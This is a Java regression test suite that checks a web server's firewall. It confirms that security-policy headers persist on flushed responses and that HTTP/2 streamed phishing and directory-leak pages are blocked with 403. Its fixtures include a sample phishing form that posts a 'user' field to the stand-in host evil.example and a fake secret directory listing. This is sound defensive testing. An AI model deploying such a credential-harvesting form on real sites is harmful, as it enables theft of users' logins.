package com.openweb.owc.tests;

import static org.assertj.core.api.Assertions.assertThat;

import java.io.IOException;
import java.net.URI;
import java.net.http.HttpClient;
import java.net.http.HttpRequest;
import java.net.http.HttpResponse;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;
import java.time.Duration;

import jakarta.servlet.http.HttpServlet;
import jakarta.servlet.http.HttpServletRequest;
import jakarta.servlet.http.HttpServletResponse;

import org.junit.jupiter.api.AfterEach;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.api.io.TempDir;

import com.openweb.owc.bootstrap.OwcServer;
import com.openweb.owc.bootstrap.OwcServerBuilder;
import com.openweb.owc.servlet.DefaultServlet;

/**
 * 2026-12-26 R6 严格审查回归（r6-cross F3 / lead L2/L4）：
 *  - CSP 在已 committed 响应（静态 os.flush / sendfile / flushBuffer / h2）不再缺失（CSP 提前到应用链之前设置）；
 *  - WAF 响应侧（CRS/钓鱼）对 h2 应用流式/flush 响应不再绕过：response.enabled 时缓冲后扫描；命中 block → 403；
 *  - detect 标记头（X-OWC-WAF: detected / X-OWC-Request-Id）对 committed-but-not-streaming 响应可补写；
 *  - 正常 h2 大响应（无命中）仍 200（WAF 响应扫描启用时整包缓冲，属设计行为）。
 */
class WafResponseCommitRegressionTest {

    private static final String LEAK_HTML = "<html><head><title>Index of /secret</title></head><body>"
            + "<h1>Index of /secret</h1><a href=\"../\">Parent</a></body></html>";
    private static final String NORMAL_HTML = "<html><body><h1>Normal page</h1><p>hello</p></body></html>";

    private static final String PHISH_HTML;
    private static final String BIG_OK_HTML;

    static {
        StringBuilder ph = new StringBuilder("<html><body><form action=\"https://evil.example/login\" method=\"post\">"
                + "<input name=\"user\"></form>");
        while (ph.length() < 9_000) {
            ph.append("<!-- padding -->");
        }
        ph.append("</body></html>");
        PHISH_HTML = ph.toString();
        StringBuilder ok = new StringBuilder("<html><body><h1>Big normal page</h1>");
        while (ok.length() < 9_000) {
            ok.append("<!-- padding -->");
        }
        ok.append("</body></html>");
        BIG_OK_HTML = ok.toString();
    }

    @TempDir
    Path tempDir;

    private OwcServer server;
    private final HttpClient http = HttpClient.newBuilder().version(HttpClient.Version.HTTP_1_1)
            .connectTimeout(Duration.ofSeconds(3)).build();
    private Path docroot;

    /** 动态响应：flush-ok（flushBuffer 正常页）、leak（泄漏页；?1 flushBuffer）、phish（9KB 钓鱼页）、ok-big（9KB 正常页）。 */
    public static class DynamicServlet extends HttpServlet {
        private static final long serialVersionUID = 1L;

        @Override
        protected void doGet(HttpServletRequest req, HttpServletResponse resp) throws IOException {
            resp.setContentType("text/html;charset=UTF-8");
            switch (req.getRequestURI()) {
                case "/flush-ok" -> {
                    resp.getWriter().write(NORMAL_HTML);
                    resp.flushBuffer();
                }
                case "/leak" -> {
                    resp.getWriter().write(LEAK_HTML);
                    if ("1".equals(req.getQueryString())) {
                        resp.flushBuffer();
                    }
                }
                case "/phish" -> resp.getWriter().write(PHISH_HTML);
                case "/ok-big" -> resp.getWriter().write(BIG_OK_HTML);
                default -> resp.sendError(404);
            }
        }
    }

    private void start(String wafJson) throws Exception {
        docroot = tempDir.resolve("docroot");
        Files.createDirectories(docroot);
        Files.writeString(docroot.resolve("small.html"), NORMAL_HTML, StandardCharsets.UTF_8);
        byte[] big = new byte[56 * 1024];
        StringBuilder b = new StringBuilder(56 * 1024 + 64).append(LEAK_HTML);
        while (b.length() < big.length) {
            b.append("<!-- padding -->");
        }
        Files.writeString(docroot.resolve("big-leak.html"), b.substring(0, big.length), StandardCharsets.UTF_8);
        Files.writeString(docroot.resolve("small-leak.html"), LEAK_HTML, StandardCharsets.UTF_8);
        Path conf = tempDir.resolve("conf");
        Files.createDirectories(conf);
        Path cfg = conf.resolve("server.json");
        Files.writeString(cfg, "{ \"waf\": " + wafJson + " }", StandardCharsets.UTF_8);
        server = OwcServerBuilder.create().baseDir(tempDir).configFile(cfg).port(0)
                .webapp(ctx -> {
                    ctx.addServlet("static", new DefaultServlet(docroot)).addMapping("/*");
                    ctx.addServlet("dyn", DynamicServlet.class).addMapping("/flush-ok", "/leak", "/phish", "/ok-big");
                }).start();
    }

    @AfterEach
    void stop() throws Exception {
        if (server != null) {
            server.stop();
        }
    }

    private HttpResponse<byte[]> get(String path) throws Exception {
        HttpRequest req = HttpRequest.newBuilder(URI.create("http://127.0.0.1:" + server.port() + path))
                .timeout(Duration.ofSeconds(20)).GET().build();
        return http.send(req, HttpResponse.BodyHandlers.ofByteArray());
    }

    @Test
    void cspIsAppliedToCommittedStaticSendfileAndFlushedResponses() throws Exception {
        // CSP-only（waf.enabled=false）：文档承诺 CSP 可独立生效；覆盖 small 静态(os.flush)/大文件 sendfile/动态 flush。
        start("""
                { "enabled": false,
                  "response": { "enabled": false,
                    "csp": { "enabled": true, "policy": "default-src 'self'", "reportOnly": false } } }
                """);
        for (String path : new String[]{"/small.html", "/big-leak.html", "/flush-ok", "/leak"}) {
            HttpResponse<byte[]> r = get(path);
            assertThat(r.statusCode()).as(path + " status").isEqualTo(200);
            assertThat(r.headers().firstValue("Content-Security-Policy")).as(path + " CSP（已 committed 响应也不得缺失）")
                    .contains("default-src 'self'");
        }
    }

    @Test
    void detectHeaderIsAddedToCommittedBufferedResponses() throws Exception {
        start("""
                { "enabled": true, "mode": "detect", "anomalyThreshold": 4,
                  "response": { "enabled": true, "crs": true, "phishing": false,
                    "csp": { "enabled": true, "policy": "default-src 'self'", "reportOnly": false } } }
                """);
        // h1 flushBuffer 响应（旧实现：detect 头 setHeader 在 committed 后 no-op）；静态小文件（DefaultServlet os.flush）。
        for (String path : new String[]{"/leak?1", "/small-leak.html"}) {
            HttpResponse<byte[]> r = get(path);
            assertThat(r.statusCode()).as(path + " detect 模式放行").isEqualTo(200);
            assertThat(r.headers().firstValue("X-OWC-WAF")).as(path + " detect 头").contains("detected");
            assertThat(r.headers().firstValue("X-OWC-Request-Id")).as(path + " request id").isPresent();
            assertThat(r.headers().firstValue("Content-Security-Policy")).as(path + " CSP").isPresent();
        }
    }

    @Test
    void h2StreamingPhishingAndFlushedLeakAreBlockedInsteadOfBypassed() throws Exception {
        start("""
                { "enabled": true, "mode": "block", "anomalyThreshold": 4,
                  "response": { "enabled": true, "crs": true, "phishing": true,
                    "csp": { "enabled": true, "policy": "default-src 'self'", "reportOnly": false } } }
                """);
        try (H2TestClient client = new H2TestClient(server.port())) {
            client.connectPriorKnowledge();
            client.sendGet(1, "/phish");
            H2TestClient.Response phish = client.awaitEnd(1, 10_000);
            assertThat(phish).isNotNull();
            assertThat(phish.status).as("F3：h2 9KB 钓鱼响应必须 403（旧实现 200 绕过或日志 blocked 但 200 截断）")
                    .isEqualTo(403);
            assertThat(phish.header("x-owc-waf")).isEqualTo("blocked");
            assertThat(phish.bodyText()).contains("Request blocked by OWC WAF").doesNotContain("evil.example");
            assertThat(phish.header("content-security-policy")).as("403 拦截页也带早置 CSP").contains("default-src 'self'");

            client.sendGet(3, "/leak?1"); // 小泄漏页 + flushBuffer：旧实现 h2 已流式发送 → WAF 无法拦
            H2TestClient.Response leak = client.awaitEnd(3, 10_000);
            assertThat(leak).isNotNull();
            assertThat(leak.status).as("h2 flush 的泄漏响应也必须 403").isEqualTo(403);
            assertThat(leak.header("x-owc-waf")).isEqualTo("blocked");

            client.sendGet(5, "/ok-big"); // 正常 9KB h2 响应仍 200 + CSP（WAF response enabled → 整包缓冲）
            H2TestClient.Response ok = client.awaitEnd(5, 10_000);
            assertThat(ok).isNotNull();
            assertThat(ok.status).isEqualTo(200);
            assertThat(ok.bodyText()).isEqualTo(BIG_OK_HTML);
            assertThat(ok.header("content-security-policy")).contains("default-src 'self'");
        }
    }
}
